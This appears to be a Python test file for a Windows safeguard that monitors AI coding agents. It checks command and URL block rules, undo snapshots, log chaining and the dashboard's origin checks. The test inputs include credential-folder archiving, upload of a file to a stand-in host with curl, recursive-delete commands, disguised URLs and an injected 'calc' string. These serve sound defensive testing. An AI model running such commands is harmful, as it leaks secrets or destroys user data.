import http.client
import json
import os
import subprocess
import sys
import unittest
from pathlib import Path
from unittest import mock

import setup_agentguard as setup
from agwin import dashboard, guard, hooks, notify, policy, rules, runner, scanner, snapshot, state
from _testutil import tmpdir


def decision(command):
    return rules.check_command(command).decision


class RuleTests(unittest.TestCase):
    def test_private_folders_without_a_slash(self):
        for cmd in ("tar cf x.tar ~/.ssh ", 'type "C:\\Users\\a\\.aws"', "cat .kube; dir"):
            self.assertEqual(decision(cmd), "block", cmd)

    def test_short_forms_of_recursive_delete(self):
        for cmd in ("del /f/s/q C:\\x", "rd /q/s C:\\x", "del/s/q C:\\x", "Remove-Item C:\\x -Rec -Fo"):
            self.assertEqual(decision(cmd), "block", cmd)
        for cmd in ("del notes.txt", "Remove-Item a.txt -Force"):
            self.assertEqual(decision(cmd), "allow", cmd)

    def test_url_spellings(self):
        for url in ("https:\\\\evil.example\\@github.com", "https:/evil.example", "https://evil.example\\.github.com/",
                    "ht\ttps://evil.example/"):
            self.assertEqual(rules.check_url(url).decision, "block", url)
        self.assertEqual(rules.check_url("https://github.com/a").decision, "allow")

    def test_addresses_without_https(self):
        for cmd in ("curl evil.example", "curl.exe -s evil.example/x", "wget -q evil.example:8080/x", "iwr evil.example -OutFile a.txt",
                    "curl 203.0.113.5/x", "curl -d @notes.txt evil.example"):
            self.assertEqual(decision(cmd), "block", cmd)
        for cmd in ("curl https://github.com/a -o out.zip", "curl github.com/a -o out.zip", "iwr https://github.com/a -Out out.zip",
                    "which curl python3.11", "echo \"install curl and edit config.yaml\"", "ls /etc/ssh "):
            self.assertNotEqual(decision(cmd), "block", cmd)


class HookTests(unittest.TestCase):
    def test_search_patterns_are_checked(self):
        for args in ({"include_pattern": ".env"}, {"includes": ["*.py", ".env"]}, {"file_pattern": ".env"}):
            found = hooks._calls("grep_search", dict(args, pattern="KEY"))
            self.assertTrue(any(r["path"].endswith(".env") for r in found), (args, found))
        found = hooks._calls("read_many_files", {"include": [".env", "a.py"]})
        self.assertIn(".env", [r["path"] for r in found])


class FileTests(unittest.TestCase):
    def test_undo_keeps_files_that_were_not_copied(self):
        with tmpdir() as td:
            project, snap = Path(td) / "p", Path(td) / "s"
            project.mkdir()
            (project / "a.txt").write_text("a", encoding="utf-8")
            (project / "locked.db").write_text("b", encoding="utf-8")
            real = snapshot._sha256

            def sha(path):
                if Path(path).name == "locked.db":
                    raise PermissionError("in use")
                return real(path)
            with mock.patch.object(snapshot, "_sha256", sha):
                manifest = snapshot.take_snapshot(project, snap)
            self.assertEqual(manifest["skipped"], ["locked.db"])
            (project / "new.txt").write_text("n", encoding="utf-8")
            snapshot.restore_snapshot(project, snap)
            self.assertTrue((project / "locked.db").exists())
            self.assertFalse((project / "new.txt").exists())
            with self.assertRaises(ValueError):
                snapshot.restore_files(project, snap, ["locked.db"])
            with self.assertRaises(ValueError):
                snapshot.restore_files(project, snap, [".git/config"])

    def test_undo_stops_without_a_backup(self):
        with tmpdir() as td:
            home, project = Path(td) / "h", Path(td) / "p"
            project.mkdir()
            state.ensure_dirs(home)
            (project / "a.txt").write_text("old", encoding="utf-8")
            snapshot.take_snapshot(project, home / "snapshots" / "s1")
            state.write_json(state.session_file(home, "s1"), {"project": str(project), "snapshot": str(home / "snapshots" / "s1")})
            (project / "a.txt").write_text("new", encoding="utf-8")
            with mock.patch.object(snapshot, "take_snapshot", side_effect=OSError("disk full")):
                with self.assertRaises(ValueError):
                    runner.undo_session(home, "s1", yes=True)
            self.assertEqual((project / "a.txt").read_text(encoding="utf-8"), "new")

    def test_json_with_byte_order_mark(self):
        with tmpdir() as td:
            (Path(td) / "policy.json").write_text('{"extra_deny_paths": ["x"]}', encoding="utf-8-sig")
            self.assertEqual(policy.load_policy(None, td)[0]["extra_deny_paths"], ["x"])
            self.assertEqual(state.read_json(Path(td) / "policy.json"), {"extra_deny_paths": ["x"]})

    def test_two_programs_write_one_log(self):
        with tmpdir() as td:
            code = ("import sys; from agwin.events import EventLog; log = EventLog(sys.argv[1], 's')\n"
                    "for i in range(40): log.emit('system', target='x' * (9000 if i % 9 == 0 else 9), decision='allow', reason='r')")
            root = str(Path(__file__).resolve().parent.parent)
            both = [subprocess.Popen([sys.executable, "-c", code, str(td)], cwd=root) for _ in range(2)]
            self.assertEqual([p.wait(60) for p in both], [0, 0])
            lines = (state.session_events_file(Path(td), "s")).read_text(encoding="utf-8").splitlines()
            hashes = [json.loads(x) for x in lines]
            self.assertEqual(len(hashes), 80)
            for before, after in zip(hashes, hashes[1:]):
                self.assertEqual(after["prev"], before["hash"])


class ProgramTests(unittest.TestCase):
    def test_gate_refuses_web_pages_and_foreign_sessions(self):
        with tmpdir() as td:
            state.ensure_dirs(td)
            state.write_json(state.session_file(td, "mine"), {"session": "mine", "project": str(td)})
            srv = dashboard.DashboardServer(Path(td), sid="mine", port=0)
            srv.start()
            try:
                def post(extra):
                    con = http.client.HTTPConnection("127.0.0.1", srv.port, timeout=10)
                    con.request("POST", "/api/gate", json.dumps({"tool": "bash", "command": "echo hi", "session": "other"}),
                                dict({"Content-Type": "application/json"}, **extra))
                    return con.getresponse().status
                self.assertEqual(post({"Origin": "https://evil.example"}), 403)
                self.assertEqual(post({}), 200)
                self.assertFalse(state.session_events_file(Path(td), "other").exists())
                second = dashboard._Server
                with self.assertRaises(OSError):
                    second(("127.0.0.1", srv.port), dashboard.BaseHTTPRequestHandler)
            finally:
                srv.stop()

    def test_store_python_is_not_exempt(self):
        base = "C:\\Program Files\\WindowsApps\\X\\"
        for name, exempt in (("python3.12.exe", False), ("node.exe", False), ("Claude.exe", True)):
            with mock.patch.object(guard.procs, "image_path", return_value=base + name):
                self.assertEqual(guard.is_store_process(1), exempt, name)

    def test_alert_text_is_never_script(self):
        seen = []

        def run(args, **kw):
            seen.append((Path(args[-1]).read_text(encoding="utf-8-sig"), kw["env"]))
            return mock.Mock(returncode=0)
        with tmpdir() as td, mock.patch.dict(os.environ, {"AG_HOME": str(td)}), mock.patch.object(notify.subprocess, "run", run):
            notify.toast("t", "\u2019); calc; (\u2019")
        if os.name == "nt":
            self.assertNotIn("calc", seen[0][0])
            self.assertIn("calc", seen[0][1]["AG_TOAST_TEXT"])

    def test_npm_audit_with_details(self):
        report = {"vulnerabilities": {"x": {"severity": "high", "via": [{"title": "Bad thing"}, "y"]}}}
        with tmpdir() as td, mock.patch.object(scanner.tools, "find", return_value="npm"), \
                mock.patch.object(scanner.subprocess, "run", return_value=mock.Mock(stdout=json.dumps(report), stderr="")):
            (Path(td) / "package-lock.json").write_text("{}", encoding="utf-8")
            (Path(td) / "package.json").write_text("{}", encoding="utf-8")
            text = json.dumps(scanner.dependency_checks(Path(td), ["package.json"], deep=True))
        self.assertIn("Bad thing", text)

    def test_installer_refuses_a_drive(self):
        with tmpdir() as td:
            (Path(td) / "ag.exe").write_text("x", encoding="utf-8")
            with mock.patch.object(setup, "resource", return_value=Path(td)), mock.patch.object(setup, "_ag") as ag:
                with self.assertRaises(ValueError):
                    setup.install(Path(Path(td).anchor))
            ag.assert_not_called()


if __name__ == "__main__":
    unittest.main()
